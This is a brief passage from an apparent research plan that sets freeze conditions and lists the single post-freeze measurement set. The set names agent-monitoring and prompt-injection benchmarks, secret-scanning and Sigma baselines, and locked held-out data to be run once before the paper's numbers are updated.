* every gate test of section 4 passes; the token scan finds nothing;
* nothing is tuned on these counts; a change after this check means a new plan, written first.

### After the freeze: the single measurement set (from the scope-lock entry of 6 Dec)

MonitoringBench, AgentDojo logs and SWE-chat (practice halves); the gitleaks and Sigma baselines; one LLM-monitor
baseline (the stored monitor scores, option b); the memory count (session dependence); the live AgentDojo A/B run;
CodeIPI (unseen); and the locked halves, run once. Then the paper's numbers are updated once and the two paper
audits are re-run on the changed numbers.
